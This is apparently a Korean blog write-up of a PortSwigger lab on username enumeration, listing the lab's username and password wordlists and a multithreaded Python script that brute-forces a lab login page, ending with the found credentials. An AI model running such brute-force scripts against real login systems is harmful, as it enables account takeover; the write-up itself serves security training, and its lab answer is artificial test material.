---
title: "Username enumeration via different responses"
date: 2026-05-22 01:16:00 +0900
categories: ["PortSwigger", "Authentication"]
tags: []
render_with_liquid: false
notion_id: "367eaafe-e12e-8095-95a3-d1a70cec1f35"
notion_url: "https://app.notion.com/p/Username-enumeration-via-different-responses-367eaafee12e809595a3d1a70cec1f35"
notion_last_edited: "2026-12-17T15:10:00.000Z"
---

<div class="notion-page" markdown="1">

출처: <a href="https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses">https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses</a>

### 문제 설명  
{: id="문제-설명"}

이 실습은 사용자 이름 열거와 비밀번호 무차별 대입 공격에 취약하다. 이 실습에는 예측 가능한 사용자 이름과 비밀번호를 가진 계정이 있으며, 다음 단어 목록에서 찾을 수 있다.

- 사용자 이름 후보
- 비밀번호 후보
{: .notion-bulleted-list-item}

실습을 해결하려면 유효한 사용자 이름을 열거하고, 해당 사용자의 비밀번호를 무차별 대입한 다음, 해당 사용자의 계정 페이지에 접근해야 한다.

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### 문제 풀이 
{: id="문제-풀이"}

<div class="notion-columns" markdown="1">

<div class="notion-column" style="flex: 0.5000 1 0%" markdown="1">

#### usernames
{: id="usernames"}

```plaintext
carlos
root
admin
test
guest
info
adm
mysql
user
administrator
oracle
ftp
pi
puppet
ansible
ec2-user
vagrant
azureuser
academico
acceso
access
accounting
accounts
acid
activestat
ad
adam
adkit
admin
administracion
administrador
administrator
administrators
admins
ads
adserver
adsl
ae
af
affiliate
affiliates
afiliados
ag
agenda
agent
ai
aix
ajax
ak
akamai
al
alabama
alaska
albuquerque
alerts
alpha
alterwind
am
amarillo
americas
an
anaheim
analyzer
announce
announcements
antivirus
ao
ap
apache
apollo
app
app01
app1
apple
application
applications
apps
appserver
aq
ar
archie
arcsight
argentina
arizona
arkansas
arlington
as
as400
asia
asterix
at
athena
atlanta
atlas
att
au
auction
austin
auth
auto
autodiscover

```

</div>

<div class="notion-column" style="flex: 0.5000 1 0%" markdown="1">

#### passwords
{: id="passwords"}

```plaintext
123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
123123
baseball
abc123
football
monkey
letmein
shadow
master
666666
qwertyuiop
123321
mustang
1234567890
michael
654321
superman
1qaz2wsx
7777777
121212
000000
qazwsx
123qwe
killer
trustno1
jordan
jennifer
zxcvbnm
asdfgh
hunter
buster
soccer
harley
batman
andrew
tigger
sunshine
iloveyou
2000
charlie
robert
thomas
hockey
ranger
daniel
starwars
klaster
112233
george
computer
michelle
jessica
pepper
1111
zxcvbn
555555
11111111
131313
freedom
777777
pass
maggie
159753
aaaaaa
ginger
princess
joshua
cheese
amanda
summer
love
ashley
nicole
chelsea
biteme
matthew
access
yankees
987654321
dallas
austin
thunder
taylor
matrix
mobilemail
mom
monitor
monitoring
montana
moon
moscow

```

</div>

</div>

<div class="notion-blank"></div>

#### usernames and passwd brutefocing
{: id="usernames-and-passwd-brutefocing"}

후보들을 모두 burp 에서 Cluster bomb attack 으로 설정하고 1 - a , 2 - b 에 넣어주고 start attack 을 수행한다. <br>(너무 느려서 python으로 대신 실행)

```python
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests

username = [
    "carlos",
    "root",
    "admin",
    "test",
    "guest",
    "info",
    "adm",
    "mysql",
    "user",
    "administrator",
    "oracle",
    "ftp",
    "pi",
    "puppet",
    "ansible",
    "ec2-user",
    "vagrant",
    "azureuser",
    "academico",
    "acceso",
    "access",
    "accounting",
    "accounts",
    "acid",
    "activestat",
    "ad",
    "adam",
    "adkit",
    "admin",
    "administracion",
    "administrador",
    "administrator",
    "administrators",
    "admins",
    "ads",
    "adserver",
    "adsl",
    "ae",
    "af",
    "affiliate",
    "affiliates",
    "afiliados",
    "ag",
    "agenda",
    "agent",
    "ai",
    "aix",
    "ajax",
    "ak",
    "akamai",
    "al",
    "alabama",
    "alaska",
    "albuquerque",
    "alerts",
    "alpha",
    "alterwind",
    "am",
    "amarillo",
    "americas",
    "an",
    "anaheim",
    "analyzer",
    "announce",
    "announcements",
    "antivirus",
    "ao",
    "ap",
    "apache",
    "apollo",
    "app",
    "app01",
    "app1",
    "apple",
    "application",
    "applications",
    "apps",
    "appserver",
    "aq",
    "ar",
    "archie",
    "arcsight",
    "argentina",
    "arizona",
    "arkansas",
    "arlington",
    "as",
    "as400",
    "asia",
    "asterix",
    "at",
    "athena",
    "atlanta",
    "atlas",
    "att",
    "au",
    "auction",
    "austin",
    "auth",
    "auto",
    "autodiscover",
]

password = [
    "123456",
    "password",
    "12345678",
    "qwerty",
    "123456789",
    "12345",
    "1234",
    "111111",
    "1234567",
    "dragon",
    "123123",
    "baseball",
    "abc123",
    "football",
    "monkey",
    "letmein",
    "shadow",
    "master",
    "666666",
    "qwertyuiop",
    "123321",
    "mustang",
    "1234567890",
    "michael",
    "654321",
    "superman",
    "1qaz2wsx",
    "7777777",
    "121212",
    "000000",
    "qazwsx",
    "123qwe",
    "killer",
    "trustno1",
    "jordan",
    "jennifer",
    "zxcvbnm",
    "asdfgh",
    "hunter",
    "buster",
    "soccer",
    "harley",
    "batman",
    "andrew",
    "tigger",
    "sunshine",
    "iloveyou",
    "2000",
    "charlie",
    "robert",
    "thomas",
    "hockey",
    "ranger",
    "daniel",
    "starwars",
    "klaster",
    "112233",
    "george",
    "computer",
    "michelle",
    "jessica",
    "pepper",
    "1111",
    "zxcvbn",
    "555555",
    "11111111",
    "131313",
    "freedom",
    "777777",
    "pass",
    "maggie",
    "159753",
    "aaaaaa",
    "ginger",
    "princess",
    "joshua",
    "cheese",
    "amanda",
    "summer",
    "love",
    "ashley",
    "nicole",
    "chelsea",
    "biteme",
    "matthew",
    "access",
    "yankees",
    "987654321",
    "dallas",
    "austin",
    "thunder",
    "taylor",
    "matrix",
    "mobilemail",
    "mom",
    "monitor",
    "monitoring",
    "montana",
    "moon",
    "moscow",
]

URL = "https://0a0c000f047ec7e586fd2c7c0045001e.web-security-academy.net/login"
MAX_WORKERS = 15
RESULT_FILE = "result.txt"
RESULT = []
RESULT_LOCK = threading.Lock()
_thread_local = threading.local()


def get_session():
    if not hasattr(_thread_local, "session"):
        _thread_local.session = requests.Session()
    return _thread_local.session


def try_login(user, pwd):
    data = {"username": user, "password": pwd}
    try:
        res = get_session().post(URL, data=data, timeout=10, allow_redirects=False)
        return (user, pwd, res.status_code, len(res.content))
    except requests.RequestException as e:
        return (user, pwd, None, str(e))


combinations = [(user, pwd) for user in username for pwd in password]

with open(RESULT_FILE, "w", encoding="utf-8") as f, \
        ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
    f.write("Username, Password, Status Code, Content Length\n")
    f.flush()
    futures = [executor.submit(try_login, user, pwd) for user, pwd in combinations]
    for future in as_completed(futures):
        user, pwd, status_code, content_length = future.result()
        line = f"{user}, {pwd}, {status_code}, {content_length}"
        print(f"Trying username: {user}, password: {pwd} => Status Code: {status_code}, Content Length: {content_length}")
        with RESULT_LOCK:
            RESULT.append((user, pwd, status_code, content_length))
            f.write(line + "\n")
            f.flush()

print(f"모든 요청 완료: {len(RESULT)} / {len(combinations)}")
print("Username, Password, Status Code, Content Length")
for user, pwd, status_code, content_length in RESULT:
    print(f"{user}, {pwd}, {status_code}, {content_length}")

```

![Snapzy\_2026-12-18\_00-08-04\_277](/assets/img/notion/367eaafee12e809595a3d1a70cec1f35/Snapzy_2026-12-18_00-08-04_277.png){: w="710" h="157" }

로그인 실패 응답이 사용자 이름의 존재 여부에 따라 달랐다. 이 차이로 유효한 사용자 이름을 구별할 수 있었으며, 이후 확인한 계정으로 로그인해 계정 페이지에 접근했다.

<code>apollo / dallas</code>

<div class="notion-blank"></div>

</div>
